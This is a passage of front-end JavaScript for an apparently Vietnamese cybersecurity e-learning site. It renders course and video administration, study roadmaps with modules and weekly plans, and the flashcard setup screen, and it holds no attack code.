  const cs = D.acourses || [], c = cs.find(x => x.id === arg);
  if (c) return vCourseAdmin(c);
  const cur = (curCourse() || {}).id, sum = k => cs.reduce((a, x) => a + (typeof x[k] === 'number' ? x[k] : x[k].length), 0);
  const tile = (icn, k, v, d) => `<div class="tile"><span class="k">${ic(icn)}${k}</span><span class="v">${v}</span><span class="d">${d}</span></div>`;
  const feats = x => { const f = x.feats || {}; return [f.rm && 'Lộ trình', f.qz && `Thi thử · ${f.qz} câu`, f.fc && 'Flashcard', f.lab && 'Lab terminal', f.scn && 'Tình huống', f.ctf && `CTF · ${f.ctf} thử thách`, x.docs && `Tài liệu · ${x.docs}`, x.videos.length && `Video · ${x.videos.length}`].filter(Boolean); };
  const form = CRS_NEW ? `<form class="card stack" data-form="crsnew"><div class="card-h"><h2>Tạo khóa học mới</h2><button type="button" class="icon-btn" data-act="crsnewx" aria-label="Đóng">${ic('x')}</button></div>
    <div class="ac-form">${crsFields('kn', {})}</div>
    <p class="xs muted">Khóa mới là khóa video: thêm bài giảng YouTube, học viên bình luận, xếp hạng theo số bài đã xem. Sau khi tạo, vào <a href="#/lop-hoc">Lớp học</a> để mở lớp và lấy mã đăng ký.</p>
    <div class="row"><button class="btn">${ic('plus')}Tạo khóa học</button><button type="button" class="btn ghost" data-act="crsnewx">Hủy</button></div></form>` : '';
  return `<div class="page"><div class="page-head"><div><h1>Khóa học</h1><p class="sub">Học viên vào khóa qua lớp của khóa đó và chỉ thấy khóa mình được ghi danh. Xếp hạng tính riêng từng khóa.</p></div>
     ${CRS_NEW ? '' : `<button class="btn" data-act="crsnew">${ic('plus')}Tạo khóa học</button>`}</div>
   ${form}
   <div class="grid g4">${tile('book', 'Khóa học', cs.length, 'đang mở')}${tile('cls', 'Lớp', sum('classes'), 'trên mọi khóa')}${tile('users', 'Lượt ghi danh', sum('students'), 'một học viên có thể học nhiều khóa')}${tile('doc', 'Tài liệu · video', sum('docs') + ' · ' + sum('videos'), 'đã đăng')}</div>
   <div class="crs-grid">${cs.map(x => `<section class="card crs-adm ${x.id === cur ? 'cur' : ''}">
     <div class="row between"><span class="pill ${x.kind === 'defense' ? 'acc' : x.kind === 'ctf' ? 'warn' : ''}">${crsTag(x)}</span>${x.id === cur ? '<span class="pill ok">Đang chọn</span>' : ''}</div>
     <h2>${esc(x.name)}</h2><p class="muted small crs-desc">${esc(x.desc || 'Chưa có mô tả.')}</p>
     <div class="crs-stats"><div><b class="num">${x.classes}</b><span>lớp</span></div><div><b class="num">${x.students}</b><span>học viên</span></div><div><b class="num">${x.docs || 0}</b><span>tài liệu</span></div><div><b class="num">${x.videos.length}</b><span>video</span></div></div>
     <div class="crs-feats">${feats(x).map(f => `<span class="chip">${esc(f)}</span>`).join('') || '<span class="xs muted">Chưa có nội dung.</span>'}</div>
     <div class="row crs-act">${x.id === cur ? `<a class="btn" href="#/lop">${ic('chart')}Tình hình lớp</a>` : `<button class="btn" data-act="gocourse" data-id="${x.id}" data-to="lop">Chọn khóa này</button>`}${x.kind === 'ctf' ? '' : `<a class="btn ghost" href="#/khoa-hoc/${x.id}">${ic('play')}Video</a>`}<button class="btn ghost" data-act="crsedit" data-id="${x.id}">Sửa</button>${x.kind !== 'defense' && !x.classes ? `<button class="btn danger ${delArmed === 'k' + x.id ? 'armed' : ''}" data-act="crsdel" data-id="${x.id}">${delArmed === 'k' + x.id ? 'Bấm lần nữa để xóa' : 'Xóa'}</button>` : ''}</div></section>`).join('')}</div></div>`;
}
const crsFields = (p, c) => `<label class="field" for="${p}-n">Tên khóa học<input type="text" id="${p}-n" value="${esc(c.name || '')}" maxlength="60" placeholder="Ví dụ: Lập trình nâng cao" required></label>
  <label class="field" for="${p}-d">Mô tả ngắn<textarea id="${p}-d" rows="3" maxlength="600" style="font-family:var(--body);min-height:80px">${esc(c.desc || '')}</textarea></label>`;
const vidFields = (p, v) => `<div class="grid g2" style="gap:12px"><label class="field" for="${p}-u">Link YouTube<span class="hint">Dán link video, link youtu.be hoặc cả đoạn mã nhúng</span><input type="text" id="${p}-u" value="${v.yt ? 'https://youtu.be/' + v.yt : ''}" autocomplete="off" required></label>
  <label class="field" for="${p}-t">Tiêu đề<input type="text" id="${p}-t" value="${esc(v.title || '')}" maxlength="140" required></label>
  <label class="field" for="${p}-p">Chủ đề<span class="hint">Ví dụ: Tuần 1, Bài 3, Tổng quan</span><input type="text" id="${p}-p" value="${esc(v.topic || '')}" maxlength="60"></label></div>
  <label class="field" for="${p}-d">Mô tả<textarea id="${p}-d" rows="3" maxlength="2000" style="font-family:var(--body);min-height:80px">${esc(v.desc || '')}</textarea></label>`;
function vCourseAdmin(c) {
  return `<div class="page"><div class="page-head"><div><div class="crumb"><a href="#/khoa-hoc">Khóa học</a> / ${esc(c.name)}</div><h1>${esc(c.name)}</h1><p class="sub">${c.classes} lớp · ${c.students} học viên · ${c.videos.length} video</p></div><button class="btn ghost" data-act="gocourse" data-id="${c.id}" data-to="video">${ic('play')}Xem như học viên</button></div>
   <section class="card flush"><div class="card-h"><h2>Video bài giảng</h2><span class="xs muted">Thứ tự trong danh sách là thứ tự học</span></div>
    <div class="tbl-wrap" style="margin-top:14px"><table><thead><tr><th>#</th><th>Video</th><th class="r">Bình luận</th><th class="r">Thao tác</th></tr></thead><tbody>
    ${c.videos.map((v, i) => `<tr><td class="num">${i + 1}</td><td><span class="name-cell"><img src="https://i.ytimg.com/vi/${v.yt}/default.jpg" alt="" width="64" height="48" style="border-radius:var(--r);object-fit:cover"><span style="white-space:normal"><strong>${esc(v.title)}</strong><span>${esc(v.topic)}</span></span></span></td>
      <td class="r num"><a href="#/video/${v.id}" data-act="gocourse" data-id="${c.id}" data-to="video/${v.id}">${v.comments}</a></td>
      <td class="r"><span class="row" style="justify-content:flex-end;gap:4px;flex-wrap:nowrap"><button class="btn ghost sm" data-act="vidmv" data-id="${v.id}" data-d="up" aria-label="Lên" ${i ? '' : 'disabled'}>↑</button><button class="btn ghost sm" data-act="vidmv" data-id="${v.id}" data-d="down" aria-label="Xuống" ${i < c.videos.length - 1 ? '' : 'disabled'}>↓</button><button class="btn ghost sm" data-act="videdit" data-id="${v.id}" data-c="${c.id}">Sửa</button><button class="btn danger sm ${delArmed === 'v' + v.id ? 'armed' : ''}" data-act="viddel" data-id="${v.id}">${delArmed === 'v' + v.id ? 'Bấm lần nữa để xóa' : 'Xóa'}</button></span></td></tr>`).join('') || '<tr><td colspan="4"><div class="empty">Chưa có video. Thêm video đầu tiên bên dưới.</div></td></tr>'}
    </tbody></table></div></section>
   <form class="card stack" data-form="vidnew" data-c="${c.id}" style="max-width:860px"><h2>Thêm video</h2>${vidFields('vn', {})}
    <label class="row small" style="gap:8px;font-weight:500"><input type="checkbox" id="vn-notify" checked> Gửi thông báo cho ${c.students} học viên của khóa</label>
    <div><button class="btn">${ic('plus')}Thêm video</button></div></form></div>`;
}

function vRoadmap() {
  const rc = curCourse(); if (rc && rc.kind !== 'defense') return rmOf(rc) ? vRoadmapX(rc) : `<div class="page"><div class="card empty">Khóa này chưa có lộ trình học.</div></div>`;
  need('ov', loadOv);
  if (arg) return vRoadmapModule(Number(arg));
  const L = learnedSet(), done = L.size;
  const chip = m => { const a = modAcc(m), t = a ? tone(a.p) : '';
    return `<a class="mm-mod ${L.has(m) ? 'learned' : ''}" href="#/lo-trinh/${m}" title="M${m}. ${esc(MODS[m - 1])}"><span class="mm-dot ${t}"></span><b>M${m}</b><span class="mm-t">${esc(RM.modules[m] ? RM.modules[m].vi : MODS[m - 1])}</span>${L.has(m) ? `<span class="mm-ok">${ic('check')}</span>` : ''}</a>`; };
  return `<div class="page">
   <div class="page-head"><div><h1>Lộ trình học</h1><p class="sub">20 module xếp theo bốn chức năng Protect, Detect, Respond, Predict. Bấm một module để xem sơ đồ ý, điểm cần nhớ, bài thực hành và tài liệu đọc thêm.</p></div>
    <div class="stack tight" style="min-width:200px"><div class="row between small"><span>Đã học</span><span class="num"><strong>${done}</strong>/20 module</span></div>${bar(done * 5, 'ok')}</div></div>
   ${(() => { const cv = need(courseKey(COURSE), loadCourse(COURSE)) && D[courseKey(COURSE)], v0 = cv && cv.videos[0]; return v0 ? `<a class="card vid-promo" href="#/video/${v0.id}"><span class="vid-thumb"><img src="https://i.ytimg.com/vi/${v0.yt}/mqdefault.jpg" alt=""><i>${ic('play')}</i></span><span class="grow"><span class="xs muted">Mới bắt đầu? Xem video tổng quan trước</span><strong>${esc(v0.title)}</strong><span class="small muted">${esc(v0.topic)} · ${cv.videos.length} video bài giảng</span></span><span class="go">${ic('arrow')}</span></a>` : ''; })()}
   <section class="card"><div class="card-h"><h2>Sơ đồ tổng quan</h2><div class="legend"><span><i class="c-ready"></i>Đúng ≥ 80%</span><span><i class="c-study"></i>60–79%</span><span><i class="c-help"></i>< 60%</span><span><i class="c-none"></i>Chưa làm</span></div></div>
    <div class="mm"><div class="mm-root"><span>Proactive Defense</span><small>20 module</small></div><div class="mm-branches">
     ${RM.phases.map(ph => `<div class="mm-phase mm-${ph.id}"><div class="mm-pnode"><strong>${esc(ph.name)}</strong><span>${esc(ph.vi)}</span></div><div class="mm-groups">
       ${ph.domains.map(id => DOMS.find(x => x.id === id)).filter(Boolean).map(g => `<div class="mm-group"><span class="mm-gname" title="${esc(g.name)}">D${g.id}. ${esc(g.vi)}<em>${g.w}% đề thi</em></span><div class="mm-mods">${g.mods.map(chip).join('')}</div></div>`).join('')}</div></div>`).join('')}
    </div></div>
    <div class="mm-apx"><span class="mm-gname">Phụ lục tự học<em>không thi riêng, là nền tảng</em></span><div class="mm-mods">${Object.entries(RM.appendix || {}).map(([k, x]) => `<a class="mm-mod apx" href="#/lo-trinh/${k}"><b>${k}</b><span class="mm-t">${esc(x.vi)}</span></a>`).join('')}</div></div></section>
   <div class="split">
    <section class="card"><div class="card-h"><div><h2>Kế hoạch 8 tuần gợi ý</h2><p class="small muted">Mỗi tuần: đọc sơ đồ ý, làm bài thực hành, rồi luyện 10 câu của từng module.</p></div></div>
     <div class="plan">${RM.plan.map((w, i) => { const all = w[2].length && w[2].every(m => L.has(m));
       return `<div class="plan-row ${all ? 'done' : ''}"><span class="plan-wk">${esc(w[0])}</span><div class="grow"><strong>${esc(w[1])}</strong><div class="row" style="gap:6px;margin:6px 0">${w[2].map(m => `<a class="pill ${L.has(m) ? 'ok' : 'acc'}" href="#/lo-trinh/${m}">M${m}</a>`).join('') || `<a class="pill acc" href="#/thi-thu">Thi thử tổng</a>`}</div><p class="xs muted">${esc(w[3])}</p></div></div>`; }).join('')}</div></section>
    <section class="card"><div class="card-h"><h2>Tài liệu cộng đồng</h2></div><div class="list">
     ${RM.community.map(c => `<a href="${esc(c.url)}" target="_blank" rel="noopener noreferrer"><span class="feed-ic">${ic('ext')}</span><div class="grow"><strong class="small">${esc(c.name)}</strong><p class="xs muted">${esc(c.note)}</p></div></a>`).join('')}</div>
     <p class="xs muted" style="margin-top:12px">Nội dung lộ trình tự biên soạn. Tài liệu bên ngoài chỉ dẫn link về nguồn.</p></section>
   </div>
  </div>`;
}
function vRoadmapModule(m) {
  if (isNaN(m)) return vRoadmapAppendix(String(arg).toUpperCase());
  const d = RM.modules[m]; if (!d) return `<div class="page"><div class="card empty">Không có module này. <a href="#/lo-trinh">Về lộ trình</a></div></div>`;
  const L = learnedSet(), a = modAcc(m), dom = DOMS.find(x => x.mods.includes(m)), ph = dom && RM.phases.find(p => p.domains.includes(dom.id));
  return `<div class="page">
   <div class="page-head"><div><div class="crumb"><a href="#/lo-trinh">Lộ trình học</a> / ${ph ? esc(ph.name) + ' · ' : ''}${dom ? `D${dom.id} (${dom.w}% đề) · ` : ''}M${m}</div><h1>M${m}. ${esc(d.vi)}</h1><p class="sub">${esc(MODS[m - 1])} · ${esc(d.goal)}</p></div>
    <div class="row">${ME.role === 'admin' ? '' : `<button class="btn ${L.has(m) ? 'ghost' : ''}" data-act="learn" data-m="${m}" data-on="${L.has(m) ? '' : '1'}">${ic('check')}${L.has(m) ? 'Bỏ đánh dấu đã học' : 'Đánh dấu đã học'}</button>`}<a class="btn ${L.has(m) || ME.role === 'admin' ? '' : 'ghost'}" href="#/thi-thu?mod=${m}">${ic('exam')}Luyện 10 câu M${m}</a></div></div>
   <section class="card"><div class="card-h"><h2>Sơ đồ ý</h2>${a ? `<span class="pill ${tone(a.p)} num">Bạn đúng ${a.r}/${a.n} câu (${a.p}%)</span>` : '<span class="pill">Chưa làm câu nào của module này</span>'}</div>
    <div class="mmx"><div class="mmx-c">M${m}<small>${esc(d.vi)}</small></div><div class="mmx-b">${d.map.map((b, i) => `<div class="mmx-n mmx-${i % 4}"><h4>${esc(b[0])}</h4><ul>${b[1].map(x => `<li>${esc(x)}</li>`).join('')}</ul></div>`).join('')}</div></div></section>
   <div class="split">
    <div class="stack" style="gap:16px">
     <section class="card"><div class="card-h"><h2>Phải nhớ cho kỳ thi</h2></div><div class="row" style="gap:8px">${d.keys.map(k => `<span class="pill acc" style="font-size:.84rem;padding:4px 11px">${esc(k)}</span>`).join('')}</div></section>
     <section class="card"><div class="card-h"><h2>Thực hành trên hệ thống</h2></div><div class="list">
      <a href="#/thi-thu?mod=${m}"><span class="feed-ic">${ic('exam')}</span><div class="grow"><strong class="small">Luyện 10 câu của M${m}</strong><p class="xs muted">Chế độ luyện tập: thấy đáp án và giải thích ngay.</p></div></a>
      ${d.practice.map(p => `<a href="${PRACTICE_ROUTE[p[0]]}"><span class="feed-ic">${ic(p[0] === 'lab' ? 'term' : p[0] === 'ctf' ? 'flag' : 'shield')}</span><div class="grow"><strong class="small">${esc(p[1])}</strong></div></a>`).join('')}</div></section>
    </div>
    <section class="card"><div class="card-h"><h2>Đọc thêm</h2></div><div class="list">${d.refs.map(r => `<a href="${esc(r[1])}" target="_blank" rel="noopener noreferrer"><span class="feed-ic">${ic('ext')}</span><div class="grow"><strong class="small">${esc(r[0])}</strong><p class="xs muted">${esc(r[1].replace(/^https?:\/\//, '').split('/')[0])}</p></div></a>`).join('') || '<p class="small muted">Chưa có tài liệu.</p>'}</div></section>
   </div>
   <div class="row between">${m > 1 ? `<a class="btn ghost" href="#/lo-trinh/${m - 1}">← M${m - 1}. ${esc(RM.modules[m - 1].vi)}</a>` : '<span></span>'}${m < 20 ? `<a class="btn ghost" href="#/lo-trinh/${m + 1}">M${m + 1}. ${esc(RM.modules[m + 1].vi)} →</a>` : ''}</div>
  </div>`;
}

/* ---------- lộ trình học của khóa khác Proactive Defense (vd Ethical Hacking): dữ liệu ở public/roadmap-<khóa>.js, tiến độ ở /api/roadmap ---------- */
const rmOf = c => c && (window.ROADMAPS || {})[c.id] || null;
const rmKey = id => 'rm:' + id;
const loadRm = id => () => api('roadmap?course=' + encodeURIComponent(id));
const RM_CLS = ['protect', 'detect', 'respond', 'predict', 'extra'];
function vRoadmapX(c) {
  const R = rmOf(c), adm = ME.role === 'admin', r = adm ? { learned: [] } : need(rmKey(c.id), loadRm(c.id)) && D[rmKey(c.id)];
  if (!r) return skeleton('Lộ trình học');
  const L = new Set(r.learned), n = Object.keys(R.modules).length, qs = QZ.has(c.id) && need(qzKey(c.id), loadQz(c.id)) && D[qzKey(c.id)] || null;
  const acc = m => { const x = qs && qs.mods[m]; return x && x[1] ? { p: pct(x[0], x[1]), r: x[0], n: x[1] } : null; };
  if (arg) return /^\d+$/.test(arg) ? vRoadmapXMod(c, R, L, Number(arg), qs, acc) : vRoadmapXApx(R, String(arg).toUpperCase());
  const chip = m => `<a class="mm-mod ${L.has(m) ? 'learned' : ''}" href="#/lo-trinh/${m}" title="M${m}. ${esc(R.modules[m].en)}">${qs && qs.total ? `<span class="mm-dot ${acc(m) ? tone(acc(m).p) : ''}"></span>` : ''}<b>M${m}</b><span class="mm-t">${esc(R.modules[m].vi)}</span>${L.has(m) ? `<span class="mm-ok">${ic('check')}</span>` : ''}</a>`;
  return `<div class="page">
   <div class="page-head"><div><h1>Lộ trình học</h1><p class="sub">${n} module ${esc(R.root[0])} xếp theo ${R.phases.length} chặng, từ nền tảng tới bề mặt tấn công hiện đại. Bấm một module để xem sơ đồ ý, điểm cần nhớ, bài thực hành và tài liệu đọc thêm.</p></div>
    ${adm ? '' : `<div class="stack tight" style="min-width:200px"><div class="row between small"><span>Đã học</span><span class="num"><strong>${L.size}</strong>/${n} module</span></div>${bar(L.size / n * 100, 'ok')}</div>`}</div>
   <div class="note warn" style="margin-bottom:16px">Mọi kỹ thuật chỉ được thực hành trên lab của khóa học, máy của chính bạn hoặc nền tảng luyện tập hợp pháp. Quét hay tấn công hệ thống không có văn bản ủy quyền là vi phạm pháp luật.</div>
   <section class="card"><div class="card-h"><h2>Sơ đồ tổng quan</h2>${qs && qs.total ? `<div class="legend"><span><i class="c-ready"></i>Đúng ≥ 80%</span><span><i class="c-study"></i>60–79%</span><span><i class="c-help"></i>< 60%</span><span><i class="c-none"></i>Chưa làm</span></div>` : `<span class="small muted">Tỷ trọng theo blueprint thi ${esc(R.root[1])}</span>`}</div>
    <div class="mm"><div class="mm-root"><span>${esc(R.root[0])}</span><small>${esc(R.root[1])}</small></div><div class="mm-branches">
     ${R.phases.map(ph => `<div class="mm-phase mm-${ph.id}"><div class="mm-pnode"><strong>${esc(ph.name)}</strong><span>${esc(ph.vi)}</span></div><div class="mm-groups">
       ${ph.domains.map(id => R.doms.find(x => x.id === id)).filter(Boolean).map(g => `<div class="mm-group"><span class="mm-gname" title="${esc(g.name)}">D${g.id}. ${esc(g.vi)}<em>${g.w}% đề thi</em></span><div class="mm-mods">${g.mods.map(chip).join('')}</div></div>`).join('')}</div></div>`).join('')}
    </div></div>
    <div class="mm-apx"><span class="mm-gname">Phụ lục tự học<em>không thi riêng, là nền tảng</em></span><div class="mm-mods">${Object.entries(R.appendix).map(([k, x]) => `<a class="mm-mod apx" href="#/lo-trinh/${k}"><b>${k}</b><span class="mm-t">${esc(x.vi)}</span></a>`).join('')}</div></div></section>
   <div class="split">
    <section class="card"><div class="card-h"><div><h2>Kế hoạch ${R.plan.length} tuần gợi ý</h2><p class="small muted">Mỗi tuần: đọc sơ đồ ý, làm bài thực hành, rồi tự kiểm tra từ khóa của từng module.</p></div></div>
     <div class="plan">${R.plan.map(w => { const all = w[2].length && w[2].every(m => L.has(m));
       return `<div class="plan-row ${all ? 'done' : ''}"><span class="plan-wk">${esc(w[0])}</span><div class="grow"><strong>${esc(w[1])}</strong><div class="row" style="gap:6px;margin:6px 0">${w[2].map(m => `<a class="pill ${L.has(m) ? 'ok' : 'acc'}" href="#/lo-trinh/${m}">M${m}</a>`).join('') || '<span class="pill acc">Thi thử tổng</span>'}</div><p class="xs muted">${esc(w[3])}</p></div></div>`; }).join('')}</div></section>
    <section class="card"><div class="card-h"><h2>Tài liệu cộng đồng</h2></div><div class="list">
     ${R.community.map(x => `<a href="${esc(x.url)}" target="_blank" rel="noopener noreferrer"><span class="feed-ic">${ic('ext')}</span><div class="grow"><strong class="small">${esc(x.name)}</strong><p class="xs muted">${esc(x.note)}</p></div></a>`).join('')}
     <a href="#/tai-lieu"><span class="feed-ic">${ic('doc')}</span><div class="grow"><strong class="small">Bản PDF của lộ trình</strong><p class="xs muted">Trong mục Tài liệu của khóa, tiện in hoặc đọc offline.</p></div></a></div>
     <p class="xs muted" style="margin-top:12px">Nội dung lộ trình tự biên soạn. Tài liệu bên ngoài chỉ dẫn link về nguồn.</p></section>
   </div>
  </div>`;
}
const rmRefs = refs => `<section class="card"><div class="card-h"><h2>Đọc thêm</h2></div><div class="list">${refs.map(x => `<a href="${esc(x[1])}" target="_blank" rel="noopener noreferrer"><span class="feed-ic">${ic('ext')}</span><div class="grow"><strong class="small">${esc(x[0])}</strong><p class="xs muted">${esc(x[1].replace(/^https?:\/\//, ''))}</p></div></a>`).join('')}</div></section>`;
const rmMap = (top, sub, map) => `<div class="mmx"><div class="mmx-c">${esc(top)}<small>${esc(sub)}</small></div><div class="mmx-b">${map.map((b, i) => `<div class="mmx-n mmx-${i % 4}"><h4>${esc(b[0])}</h4><ul>${b[1].map(x => `<li>${esc(x)}</li>`).join('')}</ul></div>`).join('')}</div></div>`;
function vRoadmapXMod(c, R, L, m, qs, acc) {
  const d = R.modules[m]; if (!d) return `<div class="page"><div class="card empty">Không có module này. <a href="#/lo-trinh">Về lộ trình</a></div></div>`;
  const dom = R.doms.find(x => x.mods.includes(m)), ph = dom && R.phases.find(p => p.domains.includes(dom.id)), n = Object.keys(R.modules).length;
  return `<div class="page">
   <div class="page-head"><div><div class="crumb"><a href="#/lo-trinh">Lộ trình học</a> / ${ph ? esc(ph.name) + ' · ' : ''}${dom ? `D${dom.id} (${dom.w}% đề) · ` : ''}M${m}</div><h1>M${m}. ${esc(d.vi)}</h1><p class="sub">${esc(d.en)} · ${esc(d.goal)}</p></div>
    <div class="row">${ME.role === 'admin' ? '' : `<button class="btn ${L.has(m) ? 'ghost' : ''}" data-act="rmlearn" data-c="${esc(c.id)}" data-m="${m}" data-on="${L.has(m) ? '' : '1'}">${ic('check')}${L.has(m) ? 'Bỏ đánh dấu đã học' : 'Đánh dấu đã học'}</button>`}</div></div>
   <section class="card"><div class="card-h"><h2>Sơ đồ ý</h2>${acc(m) ? `<span class="pill ${tone(acc(m).p)} num">Bạn đúng ${acc(m).r}/${acc(m).n} câu (${acc(m).p}%)</span>` : L.has(m) ? '<span class="pill ok">Đã học</span>' : ''}</div>${rmMap('M' + m, d.vi, d.map)}</section>
   <div class="split">
    <div class="stack" style="gap:16px">
     <section class="card"><div class="card-h"><h2>Phải nhớ cho kỳ thi</h2></div><div class="row" style="gap:8px">${d.keys.map(k => `<span class="pill acc" style="font-size:.84rem;padding:4px 11px">${esc(k)}</span>`).join('')}</div></section>
     <section class="card"><div class="card-h"><h2>Thực hành gợi ý</h2></div><div class="list">
      ${qs && qs.count[m] ? `<a href="#/thi-thu?mod=${m}"><span class="feed-ic">${ic('exam')}</span><div class="grow"><strong class="small">Luyện ${Math.min(10, qs.count[m])} câu của M${m}</strong><p class="xs muted">Chế độ luyện tập: thấy đáp án và giải thích ngay.</p></div></a>` : ''}
      ${d.practice.map(p => `<div class="row" style="gap:10px;align-items:flex-start"><span class="feed-ic">${ic('term')}</span><div class="grow small">${esc(p)}</div></div>`).join('')}
      <div class="row" style="gap:10px;align-items:flex-start"><span class="feed-ic">${ic('cards')}</span><div class="grow small">Tự kiểm tra: che tài liệu, vẽ lại sơ đồ ý của M${m} và giải thích từng từ khóa ở mục Phải nhớ.</div></div></div>
      <p class="xs muted" style="margin-top:10px">Chỉ thực hành trên lab được phép.</p></section>
    </div>
    ${rmRefs(d.refs)}
   </div>
   <div class="row between">${m > 1 ? `<a class="btn ghost" href="#/lo-trinh/${m - 1}">← M${m - 1}. ${esc(R.modules[m - 1].vi)}</a>` : '<span></span>'}${m < n ? `<a class="btn ghost" href="#/lo-trinh/${m + 1}">M${m + 1}. ${esc(R.modules[m + 1].vi)} →</a>` : ''}</div>
  </div>`;
}
function vRoadmapXApx(R, k) {
  const d = R.appendix[k]; if (!d) return `<div class="page"><div class="card empty">Không có phụ lục này. <a href="#/lo-trinh">Về lộ trình</a></div></div>`;
  const keys = Object.keys(R.appendix), i = keys.indexOf(k);
  return `<div class="page">
   <div class="page-head"><div><div class="crumb"><a href="#/lo-trinh">Lộ trình học</a> / Phụ lục ${k}</div><h1>Phụ lục ${k}. ${esc(d.vi)}</h1><p class="sub">${esc(d.goal)}</p></div><span class="pill">Tự học, nền tảng cho các module</span></div>
   <section class="card"><div class="card-h"><h2>Sơ đồ ý</h2></div>${rmMap('Phụ lục ' + k, d.vi, d.map)}</section>
   <div class="split">
    <section class="card"><div class="card-h"><h2>Phải nhớ</h2></div><div class="row" style="gap:8px">${d.keys.map(x => `<span class="pill acc" style="font-size:.84rem;padding:4px 11px">${esc(x)}</span>`).join('')}</div></section>
    ${rmRefs(d.refs)}
   </div>
   <div class="row between">${i > 0 ? `<a class="btn ghost" href="#/lo-trinh/${keys[i - 1]}">← Phụ lục ${keys[i - 1]}</a>` : '<span></span>'}${i < keys.length - 1 ? `<a class="btn ghost" href="#/lo-trinh/${keys[i + 1]}">Phụ lục ${keys[i + 1]} →</a>` : ''}</div>
  </div>`;
}

function vRoadmapAppendix(k) {
  const d = (RM.appendix || {})[k]; if (!d) return `<div class="page"><div class="card empty">Không có phụ lục này. <a href="#/lo-trinh">Về lộ trình</a></div></div>`;
  const keys = Object.keys(RM.appendix), i = keys.indexOf(k);
  return `<div class="page">
   <div class="page-head"><div><div class="crumb"><a href="#/lo-trinh">Lộ trình học</a> / Phụ lục ${k}</div><h1>Phụ lục ${k}. ${esc(d.vi)}</h1><p class="sub">${esc(d.en)} · ${esc(d.goal)}</p></div><span class="pill">Tự học, nền tảng cho các module</span></div>
   <section class="card"><div class="card-h"><h2>Sơ đồ ý</h2></div>
    <div class="mmx"><div class="mmx-c">Phụ lục ${k}<small>${esc(d.vi)}</small></div><div class="mmx-b">${d.map.map((b, j) => `<div class="mmx-n mmx-${j % 4}"><h4>${esc(b[0])}</h4><ul>${b[1].map(x => `<li>${esc(x)}</li>`).join('')}</ul></div>`).join('')}</div></div></section>
   <div class="split">
    <div class="stack" style="gap:16px">
     <section class="card"><div class="card-h"><h2>Phải nhớ</h2></div><div class="row" style="gap:8px">${d.keys.map(x => `<span class="pill acc" style="font-size:.84rem;padding:4px 11px">${esc(x)}</span>`).join('')}</div></section>
     ${d.practice.length ? `<section class="card"><div class="card-h"><h2>Thực hành trên hệ thống</h2></div><div class="list">${d.practice.map(p => `<a href="${PRACTICE_ROUTE[p[0]]}"><span class="feed-ic">${ic(p[0] === 'lab' ? 'term' : p[0] === 'ctf' ? 'flag' : 'shield')}</span><div class="grow"><strong class="small">${esc(p[1])}</strong></div></a>`).join('')}</div></section>` : ''}
    </div>
    <section class="card"><div class="card-h"><h2>Đọc thêm</h2></div><div class="list">${d.refs.map(r => `<a href="${esc(r[1])}" target="_blank" rel="noopener noreferrer"><span class="feed-ic">${ic('ext')}</span><div class="grow"><strong class="small">${esc(r[0])}</strong><p class="xs muted">${esc(r[1].replace(/^https?:\/\//, '').split('/')[0])}</p></div></a>`).join('')}</div></section>
   </div>
   <div class="row between">${i > 0 ? `<a class="btn ghost" href="#/lo-trinh/${keys[i - 1]}">← Phụ lục ${keys[i - 1]}</a>` : '<span></span>'}${i < keys.length - 1 ? `<a class="btn ghost" href="#/lo-trinh/${keys[i + 1]}">Phụ lục ${keys[i + 1]} →</a>` : ''}</div>
  </div>`;
}

/* ---------- flashcard ---------- */
const FLASH = window.DEFENSE_FLASH || [];
// Khóa khác Proactive Defense có bộ thẻ riêng (public/flashcards-<khóa>.js); thẻ quiz rút từ ngân hàng trắc nghiệm của khóa.
const FCC = { 'ethical-hacking': window.HACKING_FLASH || [] };
function fcCourse() { const c = curCourse(); return c && c.kind !== 'defense' && FCC[c.id] ? c.id : ''; }
const fcDeck = () => fcCourse() ? FCC[fcCourse()] : FLASH;
const fcQ = () => fcCourse() ? '&course=' + encodeURIComponent(fcCourse()) : '';
function fcModName(m) { const cc = fcCourse(), R = cc ? (window.ROADMAPS || {})[cc] : RM, x = R && R.modules[m] || (cc === 'ethical-hacking' && (window.HACKING_EXTRA_MODS || {})[m]); return x ? (x.vi || x.en) : cc ? 'Module ' + m : MODS[m - 1]; }
let FL = { phase: 'setup' }, FS = { k: { mod: '0', only: 'new', n: '20' }, q: { mod: '0', only: 'new', n: '20' } }, FDRAG = null;
const loadFlash = () => api('flash/state' + (fcCourse() ? '?course=' + encodeURIComponent(fcCourse()) : ''));
function flashStats(deck) {
  const C = D.fstate ? D.fstate.cards : {}, pre = deck === 'k' ? 'k' : 'q', total = deck === 'k' ? fcDeck().length : (D.fstate ? D.fstate.totals.q : 0);
  let known = 0, review = 0; for (const [id, v] of Object.entries(C)) if (id[0] === pre) v ? known++ : review++;
  return { total, known, review, fresh: Math.max(0, total - known - review) };
}
function thinSeg(st) {
  const parts = [['ok', st.known, 'Đã nhớ'], ['warn', st.review, 'Cần xem lại'], ['none', st.fresh, 'Chưa học']];
  return `<div class="fc-seg" role="img" aria-label="${parts.map(p => p[2] + ' ' + p[1]).join(', ')}">${parts.filter(p => p[1]).map(p => `<i class="s-${p[0]}" style="flex:${p[1]} 1 0" tabindex="0" data-tip="${p[1]} thẻ|${p[2]}"></i>`).join('')}</div>
    <div class="legend"><span><i class="c-ready"></i>Đã nhớ <strong class="num" style="color:var(--ink)">${st.known}</strong></span><span><i class="c-study"></i>Cần xem lại <strong class="num" style="color:var(--ink)">${st.review}</strong></span><span><i class="c-none"></i>Chưa học <strong class="num" style="color:var(--ink)">${st.fresh}</strong></span></div>`;
}
function vFlash() {
  const cc = fcCourse();
  if ((FL.course || '') !== cc) FL = { phase: 'setup', course: cc };
  if (FL.phase === 'play') return vFlashPlay();
  if (FL.phase === 'done') return vFlashDone();
  if (D.fstate && (D.fstate.course || '') !== cc) delete D.fstate;
  if (!need('fstate', loadFlash) || (D.fstate.course || '') !== cc) return skeleton('Flashcard');
  const DECK = fcDeck(), NM = Array.from({ length: cc ? Math.max(20, ...DECK.map(c => c.m)) : MODS.length }, (_, i) => i + 1), perMod = Math.round(DECK.length / NM.length);
  const deck = (key, title, icon, desc) => { const st = flashStats(key), f = FS[key];
    return `<section class="card stack fc-deck"><div class="row" style="gap:12px"><span class="entry-ic">${ic(icon)}</span><div class="grow"><h2>${title}</h2><p class="small muted">${desc}</p></div></div>
     ${thinSeg(st)}
     <div class="grid g2" style="gap:10px">
